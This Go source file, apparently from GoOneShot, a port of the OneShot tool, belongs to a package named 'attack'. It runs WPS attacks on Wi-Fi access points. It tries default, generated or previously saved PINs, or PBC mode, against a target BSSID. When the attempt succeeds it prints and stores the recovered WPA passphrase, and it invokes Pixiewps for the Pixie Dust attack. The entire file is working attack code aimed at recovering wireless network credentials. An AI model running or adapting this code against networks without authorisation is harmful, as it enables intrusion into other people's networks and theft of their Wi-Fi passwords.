package attack

import (
	"fmt"
	"strconv"
	"strings"

	"GoOneShot/internal/report"
	"GoOneShot/internal/ui"
)

// SingleConnection runs one connection attempt / Pixie Dust / PBC flow.
func (c *Companion) SingleConnection(bssid, pin string, pixiemode, pbcMode, showpixiecmd, pixieforce, storePinOnFail bool) bool {
	verbose := c.printDebug
	if pin == "" {
		if pixiemode {
			if tPin, ok := report.LoadPin(c.pixiewpsDir, bssid); ok {
				if strings.ToLower(ui.Readln(fmt.Sprintf("[?] Use previously calculated PIN %s? [n/Y] ", tPin))) != "n" {
					pin = tPin
				}
			}
			if pin == "" {
				pin = c.gen.GetLikely(bssid)
				if pin == "" {
					pin = "12345670"
				}
			}
		} else if !pbcMode {
			pin = c.promptWpspin(bssid)
			if pin == "" {
				pin = "12345670"
			}
		}
	}

	if pbcMode {
		c.wpsConnection(bssid, "", pixiemode, true, verbose)
		bssid = c.status.Bssid
		pin = "<PBC mode>"
	} else {
		c.wpsConnection(bssid, pin, pixiemode, false, verbose)
		if storePinOnFail && Interrupted() {
			fmt.Println("\nAborting…")
			report.SavePin(c.pixiewpsDir, bssid, pin)
			return false
		}
	}

	switch {
	case c.status.Status == "GOT_PSK":
		c.credentialPrint(pin, c.status.WpaPsk, c.status.Essid)
		if c.saveResult {
			report.SaveCredentials(c.reportsDir, bssid, c.status.Essid, pin, c.status.WpaPsk)
		}
		if !pbcMode {
			report.RemovePin(c.pixiewpsDir, bssid)
		}
		return true
	case pixiemode:
		if c.pixie.GotAll() {
			c.printWithIndicators("*", "Running Pixiewps…")
			if newPin, ok := c.pixie.Run(showpixiecmd, pixieforce); ok {
				return c.SingleConnection(bssid, newPin, false, false, false, false, true)
			}
			return false
		}
		fmt.Println("[!] Not enough data to run Pixie Dust attack")
		return false
	default:
		if storePinOnFail {
			report.SavePin(c.pixiewpsDir, bssid, pin)
		}
		return false
	}
}

func (c *Companion) promptWpspin(bssid string) string {
	pins := c.gen.GetSuggested(bssid)
	switch {
	case len(pins) > 1:
		fmt.Printf("PINs generated for %s:\n", bssid)
		fmt.Printf("%-3s %-10s %s\n", "#", "PIN", "Name")
		for i, p := range pins {
			fmt.Printf("%-3s %-10s %s\n", fmt.Sprintf("%d)", i+1), p.Pin, p.Name)
		}
		for {
			s := ui.Readln("Select the PIN: ")
			n, err := strconv.Atoi(s)
			if err == nil && n >= 1 && n <= len(pins) {
				return pins[n-1].Pin
			}
			fmt.Println("Invalid number")
		}
	case len(pins) == 1:
		fmt.Println("[i] The only probable PIN is selected:", pins[0].Name)
		return pins[0].Pin
	default:
		return ""
	}
}

func (c *Companion) credentialPrint(wpsPin, wpaPsk, essid string) {
	fmt.Printf("[+] WPS PIN: '%s'\n", wpsPin)
	fmt.Printf("[+] WPA PSK: '%s'\n", wpaPsk)
	fmt.Printf("[+] AP SSID: '%s'\n", essid)
}
